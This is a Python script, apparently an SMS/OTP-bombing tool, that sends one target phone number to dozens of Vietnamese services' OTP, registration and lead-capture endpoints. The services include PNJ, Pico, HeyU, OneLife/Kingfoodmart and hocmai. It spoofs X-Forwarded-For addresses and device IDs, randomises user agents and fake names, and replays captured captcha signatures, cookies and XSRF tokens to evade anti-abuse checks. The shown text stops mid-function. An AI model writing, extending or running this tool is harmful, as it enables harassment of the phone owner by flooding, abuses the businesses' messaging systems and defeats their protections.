import requests
import random
import string
import time
import sys
import shutil
import json
import re
import base64
import hashlib
import uuid
from urllib.parse import urlencode
from concurrent.futures import ThreadPoolExecutor, as_completed
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
from collections import OrderedDict
from threading import Lock
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def _logo_lines():
    """Cac dong logo K-TB (tra ve list, khong tu in)."""
    return [
        "█╗   ██╗        ████████╗  ██████╗ ",
        "██║ ██╔╝        ╚══██╔══╝  ██╔══██╗",
        "█████╔╝  █████╗    ██║     ██████╔╝",
        "██╔═██╗  ╚════╝    ██║     ██╔══██╗",
        "██║  ██╗           ██║     ██████╔╝",
        "╚═╝  ╚═╝           ╚═╝     ╚═════╝ ",
    ]


def banner():
    """In logo (giu lai cho code cu goi)."""
    GREEN = "\033[92m"
    RESET = "\033[0m"
    for ln in _logo_lines():
        print(GREEN + ln + RESET)

def generate_request_id():
    return str(uuid.uuid4())


def generate_random_email(domain="example.com"):
    length = random.randint(5, 10)
    email_name = "".join(
        random.choices(string.ascii_lowercase + string.digits, k=length)
    )
    return f"{email_name}@{domain}"


random_email = generate_random_email()

phone = ""
count = 0


def phonet(phone):
    if phone.startswith("0"):
        return "+84" + phone[1:]
    return phone


ho = ["Nguyễn", "Trần", "Lê", "Phạm", "Hoàng", "Huỳnh", "Vũ", "Đặng"]
ten = ["Tuấn", "Minh", "Hùng", "Anh", "Hoàng", "Đức", "Nam", "Phúc"]

NAME = f"{random.choice(ho)} {random.choice(ten)}"
BASE_URL = "https://uudai.seoulcenter.com.vn/cam-on-quy-khach"

USER_AGENTS = [
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
]


def get_agent():
    return random.choice(USER_AGENTS)

def random_headers():
    devices = [
        "SM-G998B",
        "SM-F926B",
        "SM-S901B",
        "SM-A536E",
        "SM-M526B",
        "Xiaomi 13 Pro",
        "Xiaomi 14 Ultra",
        "Redmi Note 13 Pro",
        "Redmi K70",
        "POCO X6 Pro",
        "Nubia Neo 5G",
        "Nubia Z60 Ultra",
        "Nubia Red Magic 9 Pro",
        "OPPO Find X7 Ultra",
        "OPPO Reno 11 Pro",
        "OPPO A78",
        "vivo X100 Pro",
        "iQOO 12 Pro",
        "iQOO Neo 9 Pro",
        "iPhone15,2",
        "iPhone15,3",
        "iPhone16,1",
        "iPhone16,2",
        "Pixel 8 Pro",
        "Pixel 7a",
        "M2012K11AG",
        "V2134",
        "CPH2211",
    ]
    android_versions = ["11", "12", "13", "14", "15"]
    device = random.choice(devices)
    return {
        "User-Agent": f"Dalvik/2.1.0 (Linux; U; Android {random.choice(android_versions)}; {device})",
        "X-Device-ID": hashlib.md5(str(random.random()).encode()).hexdigest()[:16],
        "X-Forwarded-For": f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
        "Accept-Language": random.choice(["vi-VN", "en-US"]),
        "Accept-Encoding": "gzip",
    }


def generate_random_string(length):
    return "".join(random.choices(string.ascii_letters + string.digits, k=length))


WHITE = "\033[97m"
DIM = "\033[2;37m"
GREEN = "\033[92m"
RED = "\033[91m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
BOLD = "\033[1m"
RESET = "\033[0m"

_LOG_LOCK = Lock()
STATS = {"ok": 0, "fail": 0, "calls": 0}


def _log(name, ok, status=None, err=None):
    with _LOG_LOCK:
        if ok:
            STATS["ok"] += 1
        else:
            STATS["fail"] += 1


def _req(name, method, url, ok=None, **kw):
    """Gui 1 request va ghi log (thay cho khoi try/except lap lai)."""
    try:
        r = requests.request(method, url, **kw)
        good = ok(r.status_code) if ok else r.status_code < 400
        _log(name, good, r.status_code)
    except Exception as e:
        _log(name, False, err=e)


def sou1():
    url = "https://a.ladipage.com/event"
    headers = {
        "Content-Type": "application/json",
        "LADI_CLIENT_ID": "7f71ce3d-47a6-4206-6175-9b609d43c221",
        "LADI_PAGE_VIEW": "5",
        "Referer": f"https://khuyenmai.seoulcenter.com.vn/cam-on-quy-khach?name=Tr%E1%BA%A7n%20tu%E1%BA%A5n&products=&phone={phone}&form_item3458=Combo%20Xu%C3%A2n%20Thanh%20Nh%C3%A3&spin_turn_left=3&cart_quantity=0",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "cross-site",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36 OPR/114.0.0.0",
    }
    data = {
        "event": "PageView",
        "store_id": "5977f59d1abc544991d43c5b",
        "time_zone": 7,
        "domain": "khuyenmai.seoulcenter.com.vn",
        "url": "https://khuyenmai.seoulcenter.com.vn/cam-on-quy-khach?...",
        "ladipage_id": "6985595d7beb82001297bf6c",
        "publish_platform": "LADIPAGEDNS",
        "data": [],
        "tracking_page": True,
    }
    _req('center', "POST", url, headers=headers, json=data, timeout=10)


def p():

    headers = {
        "Accept": "application/json",
        "Accept-Language": "vi-VN,vi;",
        "Connection": "keep-alive",
        "Content-Type": "application/json",
        "MobileMode": "user",
        "Origin": "https://ivie.vn",
        "Referer": "https://ivie.vn/",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "cross-site",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36 OPR/114.0.0.0",
        "deviceType": "web",
        "sec-ch-ua": '"Chromium";v="128", "Not;A=Brand";v="24", "Opera";v="114"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
    }
    json_data = {
        "user": {
            "password": "6172ac2267e793a6c86dfd7a0a348289",
            "telephoneNumber": {"number": phone, "dialingCode": "+84"},
            "role": 1,
        },
        "socialType": 1,
    }
    _req('p', "POST", 'https://api-produce.isofhcare.com/isofhcare/user/register', headers=headers, json=json_data, timeout=24)


def call22():
    url = "https://api-vncdn.vuiapp.vn/graphql"
    headers = {
        "Host": "api-vncdn.vuiapp.vn",
        "x-format-money": "json",
        "Accept": "*/*",
        "Accept-Language": "vi-VN",
        "Content-Type": "application/json",
        "x-debug-otp": "true",
        "Connection": "keep-alive",
        "sentry-trace": "16e5f6d1bf6344ee815d5ffb2fb5d8b0-92ec9f5c7d85c9ee",
    }
    headers.update(random_headers())
    json_data = {
        "query": "mutation requestLogin($payload: RequestLoginPayload!) {\n  requestLogin(payload: $payload) {\n    isNew\n    token\n    debug_otp\n    __typename\n  }\n}\n",
        "variables": {
            "payload": {
                "confirmSharingInformation": True,
                "otpLength": 6,
                "phoneNumber": phone,
            }
        },
        "operationName": "requestLogin",
    }
    _req('call22', "POST", url, headers=headers, json=json_data, timeout=20)


def king7():
    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
        "app-version": "70814",
        "authorization": "8996e28efe64d52bcea12d5165ebae17",
        "content-type": "application/json",
        "origin": "https://book.heyu.vn",
        "priority": "u=1, i",
        "referer": "https://book.heyu.vn/login",
        "sec-ch-ua": '"Not/A)Brand";v="8", "Chromium";v="126", "Opera";v="112"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 OPR/112.0.0.0",
    }
    json_data = {
        "phone": phone,
        "regionName": None,
        "nativeVersion": 2027,
        "reqT": 1721580987444,
    }
    _req('king7', "POST", 'https://book.heyu.vn/api/sms/send-code', headers=headers, json=json_data, timeout=15)


def pp():
    headers = {
        "Host": "api.babilala.vn",
        "phone": phone,
        "accept": "*/*",
        "lang": "vi",
        "content-type": "application/x-www-form-urlencoded",
        "x-unity-version": "2019.3.15f1",
        "user-agent": "babilala/1 CFNetwork/1335.0.3.4 Darwin/21.6.0",
        "accept-language": "vi-VN,vi;q=0.9",
    }
    _req('pp', "POST", 'https://api.babilala.vn/api/getOtp', headers=headers, timeout=15)


def king8():
    headers_1 = {
        "accept": "*/*",
        "accept-language": "vi",
        "content-type": "application/json",
        "dnt": "1",
        "origin": "https://pico.vn",
        "priority": "u=1, i",
        "referer": "https://pico.vn/",
        "region-code": "MB",
        "sec-ch-ua": '"Not)A;Brand";v="99", "Microsoft Edge";v="127", "Chromium";v="127"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-site",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36 Edg/127.0.0.0",
    }
    json_data_1 = {
        "name": NAME,
        "phone": phone,
        "provinceCode": "92",
        "districtCode": "925",
        "wardCode": "31261",
        "address": "123",
    }
    response_1 = requests.post(
        "https://auth.pico.vn/user/api/auth/register",
        headers=headers_1,
        json=json_data_1,
        timeout=15,
    )
    headers_2 = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "vi",
        "access": "206f5b6838b4e357e98bf68dbb8cdea5",
        "channel": "b2c",
        "content-type": "application/json",
        "dnt": "1",
        "origin": "https://pico.vn",
        "party": "ecom",
        "platform": "Desktop",
        "priority": "u=1, i",
        "referer": "https://pico.vn/",
        "region-code": "MB",
        "sec-ch-ua": '"Not)A;Brand";v="99", "Microsoft Edge";v="127", "Chromium";v="127"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-site",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36 Edg/127.0.0.0",
        "uuid": "cc31d0b5815a483b92f547ab8438da53",
    }
    json_data_2 = {
        "phone": phone,
    }
    response_2 = requests.post(
        "https://auth.pico.vn/user/api/auth/login/request-otp",
        headers=headers_2,
        json=json_data_2,
        timeout=15,
    )




def otp():
    headers = {
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json",
        "x-api-st": str(int(time.time() * 1000)),
        "lang-code": "300",
        "x-fingerprints-key": "7215f5f8fe8c0fd954b62940617d2083",
        "Client-Source": "WebH5",
        "Organizer-Id": "1",
    }
    headers.update(random_headers())
    json_data = {
        "phone": phone,
        "channel": "47wn352484jb9o4252uznw2ja21bd547",
        "http_referer": "https://www.google.com/",
        "fbclid": None,
        "google_client_id": "undefined",
        "ck_data": {
            "_gcl_au": "1.1.104668125.1773278960",
            "_gcl_aw": "GCL.1773278960.CjwKCAjwpcTNBhA5EiwAdO1S9nnQrrX368NxDsAat_wgJWYmxTVKx0sVWJNb2sgZcqICDWPnvdp-4RoCGakQAvD_BwE",
            "_gcl_gs": "2.1.k1$i1773278956$u83190603",
        },
        "query_data": {
            "channel_code": "bj484253nw74",
            "oid": "1",
            "gad_source": "1",
            "gad_campaignid": "23571018883",
            "gbraid": "0AAAAAB15QvdRaipbqweYNrTPaPXqvxqqh",
            "gclid": "CjwKCAjwpcTNBhA5EiwAdO1S9nnQrrX368NxDsAat_wgJWYmxTVKx0sVWJNb2sgZcqICDWPnvdp-4RoCGakQAvD_BwE",
        },
        "b": 2,
        "captcha_id": "",
        "image_url": "",
        "captcha_code": "",
        "long": "",
        "lat": "",
        "location_status": 3,
    }
    _req('otp', "POST", 'https://lvay.acvn.top/loanapi/webapi/apply_phone_code', headers=headers, json=json_data, timeout=10)


def otp2():
    try:
        r = requests.get(
            f"https://benhvienthucuc.vn/landing/thank-you/?phone={phone}",
            timeout=10,
        )
        _log("otp2", r.status_code < 400, r.status_code)
        print(f"✅ Gửi thành công: {phone}")
    except Exception as e:
        _log("otp2", False, err=e)


def otp22():
    NAME = f"{random.choice(ho)} {random.choice(ten)}"
    try:
        r = requests.get(
            f"https://khuyenmai.seoulcenter.com.vn/cam-on-quy-khach?name={NAME}products=&phone={phone}&form_item3458=Combo%20Xuân%20Thanh%20Nhã&spin_turn_left=3&cart_quantity=0",
            timeout=10,
        )
        _log("otp22", r.status_code < 400, r.status_code)
        print(f"✅ Gửi thành công: {phone} {NAME}")
    except Exception as e:
        _log("otp22", False, err=e)


def otp11():
    try:
        headers = {
            "X-Requested-With": "XMLHttpRequest",
            "Content-Type": "application/x-www-form-urlencoded",
            "Accept": "application/json, text/plain, */*",
            "tenant": "root",
            "User-Agent": get_agent(),
            "Accept-Encoding": "gzip, deflate, br",
            "x-requested-with": "XMLHttpRequest",
            "sec-ch-ua-mobile": "?1",
            "sec-fetch-site": "same-origin",
            "sec-fetch-mode": "cors",
            "sec-fetch-dest": "empty",
            "accept-language": "ar,ar-YE;q=0.9,en-US;q=0.8,en;q=0.7",
        }
        data = {
            "fullname": NAME,
            "phone": phone,
            "email": random_email,
            "nhucauhoc": "CAMBRIDGE – KHÓA LUYỆN ĐỀ TRƯỚC THI",
        }

        url = "https://hocmai.vn/new-student/"
        r = requests.post(url, headers=headers, data=data, timeout=15)
        _log("otp11", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("otp11", False, err=e)


def sms1():
    headers = {
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "vi-VN",
        "BrandCode": "ALFRESCOS",
        "Connection": "keep-alive",
        "Content-Type": "application/json",
        "DNT": "1",
        "DeviceCode": "web",
        "Origin": "https://alfrescos.com.vn",
        "Referer": "https://alfrescos.com.vn/",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "same-site",
        "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    }
    json_data = {
        "phoneNumber": phone,
        "secureHash": "fce5248b43f02bcfb034fee211a0fb40",
        "deviceId": "",
        "sendTime": 1772736195644,
        "type": 1,
        "otpType": 2,
    }
    _req('sms1', "POST", 'https://api.alfrescos.com.vn/api/v1/User/SendSms?culture=vi-VN', headers=headers, json=json_data)


def ila():
    NAME = f"{random.choice(ho)} {random.choice(ten)}"
    url = "https://a.ladipage.com/event"
    headers = {
        "Content-Type": "application/json",
        "LADI_CLIENT_ID": "e1a1ba37-a6be-4487-78f8-0922c91300d4",
        "LADI_PAGE_VIEW": "7",
        "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    }
    params = {
        "name": NAME,
        "phone": phone,
        "email": "cotenhp2888@gmail.com",
        "branch": "HN: 107 Xuân La, Xuân Đỉnh, Bắc Từ Liêm [142]",
        "job_title": "Sinh viên năm 3,4 [6]",
        "message": "",
        "brand_id": "1",
        "link_source": "https://khoahoc.ielts-fighter.com/trung-tam-ielts-v4",
        "source": "google_ads",
        "campaign_id": "72",
        "gad_source": "1",
        "gad_campaignid": "21595334625",
        "gbraid": "0AAAAAC4uUsv56SqkiCopada3pmUs3spQP",
        "gclid": "Cj0KCQiA8KTNBhD_ARIsAOvp6DK8fVt0vsu9A5vTtWCG_hdsuzeAaKcLIttHPKzHfjomfaFK0K0AT8QaAjBpEALw_wcB",
        "cart_quantity": "0",
    }
    payload = {
        "event": "PageView",
        "store_id": "5b57f38472976020da8e5611",
        "time_zone": 7,
        "domain": "khoahoc.ielts-fighter.com",
        "url": "https://khoahoc.ielts-fighter.com/thank-you",
        "ladipage_id": "6181320170f24600200bb7c7",
        "publish_platform": "LADIPAGEDNS",
        "data": [],
        "tracking_page": True,
    }
    _req('ila', "POST", url, headers=headers, params=params, json=payload, timeout=15)




def king():
    headers = {
        "domain": "kingfoodmart",
        "x-ol-thumbnail-height": "250",
        "sec-ch-ua-platform": '"Windows"',
        "Referer": "https://kingfoodmart.com/",
        "sec-ch-ua": '"Google Chrome";v="135", "Not-A.Brand";v="8", "Chromium";v="135"',
        "sec-ch-ua-mobile": "?0",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36",
        "accept": "*/*",
        "x-ol-thumbnail-width": "250",
        "content-type": "application/json",
    }
    json_data = {
        "operationName": "SendOtp",
        "variables": {
            "input": {
                "phone": phone,
                "captchaSignature": "03AFcWeA7R4-UvV29jYoF3u1O6HEmJkrEXrmlWAtiYBCkLpPm7j1iuCsfBmqNUG7wG20lyIoracCakH5Wh-t81xWmzPEiAPwJCq1Xo5gVrj_sjY8RYYYWGZVFP9r-6kTmbXcSbPmNdmcwCvQ72wAyk2tifcqIUCTVoNeZ-P7AE5jninzGJb26Y78pnr09Z7-004vwOEIaz5T_ucBo-Qj7HJUT1nwn80MwGvGgn9g-BWC-vcKEY_LzJTbe90YSsWmONdvB-uxEy3XmoXJjynL0eWfO8dQM0olXkTr9sWl1qUPbdxCV_QcKeG0CBP_GTqoMnDqHFtyrXMkXmb2bjSP4lP_XdBD-SBnvAV2A5caiuXrSv_0taqKYttnmb8PR6wrZY7P0zAyUoyuGxim06Xl2E4gOP9tP1tfD5yU0Lr2gocTB2EVAHTpPXc9OPGo30uObbjHjymZDds_czqWFkbDlTVi9dSX-I1ryMbNykkGzyUExQSDE-VEAKIcdIbVVhGxHFt5PKcV9Jlnqv6gIq_kwfJphNLM_ttJNLUZThY6dTqFy3ziwwxHKewzAcO071UcwXLAMHavsyO4u0AuaFK-CpiAY_6GhrPHTXpESlKCQpOtmw2LAtm1QO0sk3ZyxYaGjavJXC8rIYBolqXB6xjVwaBzpqKvyJ1h0uV2blVpiEPdaUoGLGNy0fGIHC-wiEgxuEsSmmpFV8DThA1n-ffvyElgsAqlmPuxW9sthapibuhGizpZgbREqlYfNNJfilRi9PqAOtJiXfXjmaeFuGDTYcyyEtTcTHg19yOY7gZ6bzoQTKie0xeA-WQLGzIgUG0VX6_v0pm2mbFD6u87SPBONx5FlCvXr59FBPrlS12PEG8xuBcOtL4gSFR8MhxpAtcHLXEFxKz1W9pKG_xMOv9216m11IpNhxxc8ofR7FM_cS4qrRPOA5PIE1LEz7KsSza81f-ChFq8UVRaEvtGwMKGqHboIqtP5Bd--uBkIpKDU3VOeJ2FO88KF6CxunQmtPGOGh4YJgMx6n3ImAXSi1Zy_memFEYudyqYFuJ5EhjsYg8fYrX6KjhpADQLD4jz9g8OtfrlG0QXavgAAOiyK-3EjXNqY-JOuKc5qqyr4AV4x44hJ1YmR32uN_1XW9w7P477UWrA-PGQbxWZEKbS9tvuFX2lo2O2T18c7Ktt-mv73k5k_u5JBfPQYdQHMT2wBSV9duIb5WtGQtoJi5TGhITyNgQ_uMFe0i8gLD-3m13FrztVh9GWPe5Siy8ubdhsry9wAICrrHPkVeAYUI9rUgUnkQZvrzB_2qwBWzBGs8_TRevDWYsYc8lhu4hSM5ArwCYDQZlJ-iyByYp7DfnBNE6zwDfFKzxD78d4Pc4WzndZVr3mlTvqu32uWcDLa2DckqnM-pBqxXGBLhTe3WS-8t1ctyl2WXiw3VAGCsY6etm2Ufg_KVXa40pF_Eke774ttL_5dcgXWPB9JTAfxzE_OimmrTQrOMYzgDtDsrII0p94E4BbMI3yAQEiAh0QqP0tEezz55z2qwMKXyalylVcQNR7TQgneImu2EAQJAjcxABv3_u8ym0DlFbY_ocdNa5GtWI2yAd_wVTVibBqMVIlbrH28B5fEIoGCBoK7XRyHjeDRDCSI3OfEMQqBG9Qz1UBKI_WZLdrKDR2l1pAR5jtdlTaYFtWBnb7dasRYZ1MUIeOvW6KbCK9lSAb7Ie407CQEs8zkv7T6YIbS6Xn2FgnfJRk6aU6Yd0KrQbIEuI2Ug2FI22-JJmlsgzCby-5-IUM6_iVqVVvmVxDwrh6OjBhup0SRWbCEpTZptlVM_RDGw8BwFCqqP9pOLo3X6F2i_w-32al9-QiIMgTukS2XsejS_pp4ZnqpkLsnKLPtwPevDtDjnbvlrUOTHPr_5XlSn6sxikaSVEphx5CNS2Dkg6x0VFHpMvRladiLLNwvbixumLEFN3Tf3VBnjAhMSR0XmriGRaTJ9FZY98Z4RReFo58SYCqmBOcsgQXNkPGfDD79CJKZdroZLn16Z6Zfezqtrk35D92tXgvZYm8Uihc25WA2HT0tcMhCyJhtA1ZOkGscCOcdFiIJoW-Y-emEgQR5zI8O_AKLMQjMDOhxbtV9w7H2SkphDer1Y0jJ78fCWg",
                "method": "ZALO",
            },
        },
        "query": "mutation SendOtp($input: SendOtpInput!) {  sendOtp(input: $input) {    otpTrackingId    __typename  }}",
    }
    _req('king', "POST", 'https://api.onelife.vn/v1/gateway/', headers=headers, json=json_data, timeout=15)




def vtsolution():
    cookies = {
        "ASP.NET_SessionId": "vo5etyjajtiy4ib2faw3znee",
        "Abp.Localization.CultureName": "vi",
        "__RequestVerificationToken": "0hb73fa4s9Aj0qDa5IGId09GuYCWZeXlNPtoEDHulaAhBnPSRIdgFK06D_87fHUUQjHndL8HWX817jTdiIBxNrKG7J6qaN4rR2tkcJzKmNI1",
        "XSRF-TOKEN": "zsAVl679RDMkWA0uDzuBL99OhxLdDbkd7j9JYrxrtJ484edCs9yGQqQyKsaSvvZsC4DNWrY4ZWLvvBA8EGAZ9UOWZNIhxnI0XjXZENRC3Jw1",
    }
    headers = {
        "accept": "application/json, text/javascript, */*; q=0.01",
        "accept-language": "vi,en-US;q=0.9,en;q=0.8,fr-FR;q=0.7,fr;q=0.6",
        "content-type": "application/json; charset=UTF-8",
        "origin": "https://gpp.com.vn",
        "referer": "https://gpp.com.vn/",
        "sec-ch-ua": '"Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
        "x-requested-with": "XMLHttpRequest",
        "x-xsrf-token": "zsAVl679RDMkWA0uDzuBL99OhxLdDbkd7j9JYrxrtJ484edCs9yGQqQyKsaSvvZsC4DNWrY4ZWLvvBA8EGAZ9UOWZNIhxnI0XjXZENRC3Jw1",
    }
    try:
        r = requests.post(
            "https://gpp.com.vn/account/LayMaXacThucDangKyTaiKhoan",
            cookies=cookies,
            headers=headers,
            json={"soDienThoai": phone},
        )
        _log("vtsolution", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("vtsolution", False, err=e)


def king1():
    headers = {
        "accept": "*/*",
        "accept-language": "vi,fr-FR;q=0.9,fr;q=0.8,en-US;q=0.7,en;q=0.6",
        "authorization": "",
        "content-type": "application/json",
        "domain": "kingfoodmart",
        "origin": "https://kingfoodmart.com",
        "priority": "u=1, i",
        "referer": "https://kingfoodmart.com/",
        "sec-ch-ua": '"Google Chrome";v="125", "Chromium";v="125", "Not.A/Brand";v="24"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    }
    json_data = {
        "operationName": "SendOtp",
        "variables": {
            "input": {
                "phone": phone,
                "captchaSignature": "HFMWt2IhJSLQ4zZ39DH0FSHgMLOxYwQwwZegMOc2R2RQwIQypiSQULVRtGIjBfOCdVY2k1VRh0VRgJFidaNSkFWlMJSF1kO2FNHkJkZk40DVBVJ2VuHmIiQy4AL15HVRhxWRcIGXcoCVYqWGQ2NWoPUxoAcGoNOQESVj1PIhUiUEosSlwHPEZ1BXlYOXVIOXQbEWJRGWkjWAkCUysD",
            },
        },
        "query": "mutation SendOtp($input: SendOtpInput!) {  sendOtp(input: $input) {    otpTrackingId    __typename  }}",
    }
    _req('king1', "POST", 'https://api.onelife.vn/v1/gateway/', headers=headers, json=json_data, timeout=15)




def king2():
    headers = {
        "accept": "*/*",
        "accept-language": "vi-VN,vi;q=0.9,fr-FR;q=0.8,fr;q=0.7,en-US;q=0.6,en;q=0.5",
        "authorization": "",
        "content-type": "application/json",
        "domain": "kingfoodmart",
        "origin": "https://kingfoodmart.com",
        "priority": "u=1, i",
        "referer": "https://kingfoodmart.com/",
        "sec-ch-ua": '"Not/A)Brand";v="8", "Chromium";v="126", "Opera";v="112"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 OPR/112.0.0.0",
    }
    json_data = {
        "operationName": "SendOtp",
        "variables": {
            "input": {
                "phone": phone,
                "captchaSignature": "AUh02gdJ2znItu66xz2_9BcBV9GpEJnBt2TLRjQR8E4oYUM8MOUaIzo9UIbYoR5iYCS1tFCgV-bXXo5aAhc4PphZgiMyaaKDNeC4MNyVDT5ME4_Sd-u0oY1gNPGS74QJAiRCJQ3aFU55oFpZpvKGID_msRlD:U=830229ce60000000",
            },
        },
        "query": "mutation SendOtp($input: SendOtpInput!) {  sendOtp(input: $input) {    otpTrackingId    __typename  }}",
    }
    _req('king2', "POST", 'https://api.onelife.vn/v1/gateway/', headers=headers, json=json_data, timeout=15)


def king3():
    cookies = {
        "CDPI_VISITOR_ID": "78166678-ea1e-47ae-9e12-145c5a5fafc4",
        "CDPI_RETURN": "New",
        "CDPI_SESSION_ID": "f3a5c6c7-2ef6-4d19-a792-5e3c0410677f",
        "XSRF-TOKEN": "eyJpdiI6Ii92NXRtY2VHaHBSZlgwZXJnOUNBUEE9PSIsInZhbHVlIjoiN3lsbjdzK0d5ZGp5cDZPNldEanpDTkY4UCtGeDVrcDhOZmN5cFhtaWNRZlVmcVo4SzNPQ1lsa2xwMjlVdml4RW9sc1BRSHgwRjVsaWhubGppaEhXZkh1ZWlER1g5Z1Q5dmxraENmdnZVWWl0d0hvYU5wVnRSYVIzYWJTenZzOUEiLCJtYWMiOiI4MzhmZDQ5YTc3ODMwMTM4ODAzNWQ2MDUzYzkxOGQ3ZGVhZmVjNjAwNjU4YjAxN2JjMmYyNGE2MWEwYmU3ZWEyIiwidGFnIjoiIn0%3D",
        "mypnj_session": "eyJpdiI6IjJVU3I0S0hSbFI4aW5jakZDeVR2YUE9PSIsInZhbHVlIjoiejdhLyttRkMzbEl6VWhBM1djaG8xb3Nhc20vd0o5Nzg1aE12SlZmbWI4MzNURGV5NzVHb2xkU3AySVNGT1UxdFhLTW83d1dRNUNlaUVNREoxdDQ0cHBRcTgvQlExcit2NlpTa3c0TzNYdGR1Nnc4aWxjZWhaRDJDTzVzSHRvVzMiLCJtYWMiOiI3MTI0OTc0MzM1YjU1MjEyNTg3N2FiZTg0NWNlY2Q1MmRkZDU1NDYyYjRmYTA4NWQ2OTcyYzFiNGQ5NDg3OThjIiwidGFnIjoiIn0%3D",
    }
    headers = {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
        "accept-language": "vi,en-US;q=0.9,en;q=0.8",
        "cache-control": "max-age=0",
        "content-type": "application/x-www-form-urlencoded",
        "dnt": "1",
        "origin": "https://www.pnj.com.vn",
        "priority": "u=0, i",
        "referer": "https://www.pnj.com.vn/customer/login",
        "sec-ch-ua": '"Not)A;Brand";v="99", "Microsoft Edge";v="127", "Chromium";v="127"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "same-origin",
        "sec-fetch-user": "?1",
        "upgrade-insecure-requests": "1",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36 Edg/127.0.0.0",
    }
    data = {
        "_method": "POST",
        "_token": "0BBfISeNy2M92gosYZryQ5KbswIDry4KRjeLwvhU",
        "type": "zns",
        "phone": phone,
    }
    _req('king3', "POST", 'https://www.pnj.com.vn/customer/otp/request', cookies=cookies, headers=headers, data=data, timeout=15)


def vinwonders():
    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "vi-VN",
        "content-type": "application/json; charset=UTF-8",
        "origin": "https://booking.vinwonders.com",
        "sec-ch-ua": '"Not/A)Brand";v="8", "Chromium";v="126", "Opera";v="112"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
        "user-agent": get_agent(),
    }
